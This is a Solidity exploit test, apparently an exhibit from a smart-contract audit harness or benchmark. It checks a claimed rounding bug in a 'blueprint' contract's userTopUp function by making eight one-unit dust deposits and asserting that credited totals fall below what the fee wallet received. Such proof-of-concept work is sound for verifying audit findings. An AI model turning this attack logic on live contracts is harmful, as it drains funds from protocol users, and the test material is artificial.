// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9010_L01_r1 is ExhibitHarness {
    address constant FEE = address(0xFEE1);

    function _dustAccount(uint256 seed) private returns (address a, uint256 credited) {
        a = vm.addr(uint256(keccak256(abi.encode("dust", seed))));
        mockToken.mint(a, 1);
        _attacker(a);
        vm.startPrank(a);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), 1);
        vm.stopPrank();
        credited = blueprint.userTopUpMp(a, address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setFeeCollectionWalletAddress(FEE);
        _protocol(FEE);

        uint256 totalCredited = 0;
        for (uint256 i = 0; i < 8; i++) {
            (, uint256 c) = _dustAccount(i);
            totalCredited += c;
        }

        uint256 actualReceived = mockToken.balanceOf(FEE);

        // Claimed bug: per-call truncation makes credited < received.
        // If no truncation exists, credited == received and this assert fails.
        assertLt(totalCredited, actualReceived, "no truncation divergence");
    }
}
